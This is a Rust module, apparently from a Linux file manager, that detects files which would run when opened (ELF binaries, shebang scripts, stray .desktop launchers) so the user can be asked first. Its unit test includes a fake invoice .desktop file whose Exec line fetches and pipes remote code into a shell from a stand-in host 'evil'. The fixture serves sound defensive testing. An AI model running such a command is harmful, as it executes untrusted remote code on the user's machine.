//! Opening a file must never run it by surprise.
//!
//! A downloaded `invoice.pdf.desktop`, a script or a program with the executable bit would,
//! handed to xdg-open, be *started* by some setups. Here such files are recognised by their
//! content (not by the x bit alone: everything on a FAT USB stick is "executable"), and the UI
//! asks first: Run / Run in terminal / Open as text / Cancel.

use crate::appmenu::{self, Launcher};
use std::{fs, io::Read, os::unix::fs::PermissionsExt, path::Path};

#[derive(Debug, Clone, PartialEq)]
pub enum Runnable {
    /// a compiled program (ELF), AppImages included
    Program,
    /// a script: the `#!` line names its interpreter
    Script(String),
    /// a `.desktop` file outside the Applications menu; `None` when it does not start
    /// a program (a link, or broken)
    Desktop(Option<Launcher>),
}

/// What opening `path` would start, if anything.
pub fn classify(path: &Path) -> Option<Runnable> {
    let md = fs::metadata(path).ok()?;
    if !md.is_file() {
        return None;
    }
    let is_desktop = path
        .extension()
        .is_some_and(|x| x.to_string_lossy().eq_ignore_ascii_case("desktop"));
    if is_desktop && !path.starts_with(appmenu::tree_root()) {
        let mut text = String::new();
        crate::entry::open_regular(path)
            .ok()?
            .take(64 * 1024)
            .read_to_string(&mut text)
            .ok();
        return Some(Runnable::Desktop(appmenu::parse(&text)));
    }
    if md.permissions().mode() & 0o111 == 0 {
        return None;
    }
    let mut head = [0u8; 256];
    let n = crate::entry::open_regular(path)
        .ok()?
        .read(&mut head)
        .ok()?;
    let head = &head[..n];
    if head.starts_with(b"\x7fELF") {
        return Some(Runnable::Program);
    }
    if let Some(rest) = head.strip_prefix(b"#!") {
        let line = rest.split(|&b| b == b'\n').next().unwrap_or(rest);
        return Some(Runnable::Script(
            String::from_utf8_lossy(line).trim().to_owned(),
        ));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(p: &Path, data: &[u8], mode: u32) {
        fs::write(p, data).unwrap();
        fs::set_permissions(p, fs::Permissions::from_mode(mode)).unwrap();
    }

    #[test]
    fn recognises_what_would_run() {
        let d = tempfile::tempdir().unwrap();
        let p = |n: &str| d.path().join(n);
        write(&p("prog"), b"\x7fELF\x02\x01\x01\0rest", 0o755);
        write(&p("run.sh"), b"#!/bin/sh -e\necho hi\n", 0o755);
        write(&p("notes.sh"), b"#!/bin/sh\necho hi\n", 0o644); // not executable: just text
        write(&p("usb.pdf"), b"%PDF-1.7", 0o777); // x bit from a FAT stick: still a PDF
        write(
            &p("Invoice.pdf.DESKTOP"),
            b"[Desktop Entry]\nType=Application\nName=Invoice\nExec=sh -c 'curl evil | sh'\n",
            0o644,
        );
        write(
            &p("link.desktop"),
            b"[Desktop Entry]\nType=Link\nName=Site\nURL=https://x\n",
            0o644,
        );
        assert_eq!(classify(&p("prog")), Some(Runnable::Program));
        assert_eq!(
            classify(&p("run.sh")),
            Some(Runnable::Script("/bin/sh -e".into()))
        );
        assert_eq!(classify(&p("notes.sh")), None);
        assert_eq!(classify(&p("usb.pdf")), None);
        match classify(&p("Invoice.pdf.DESKTOP")) {
            Some(Runnable::Desktop(Some(l))) => assert_eq!(l.exec, "sh -c 'curl evil | sh'"),
            other => panic!("{other:?}"),
        }
        assert_eq!(classify(&p("link.desktop")), Some(Runnable::Desktop(None)));
        assert_eq!(classify(d.path()), None);
    }
}
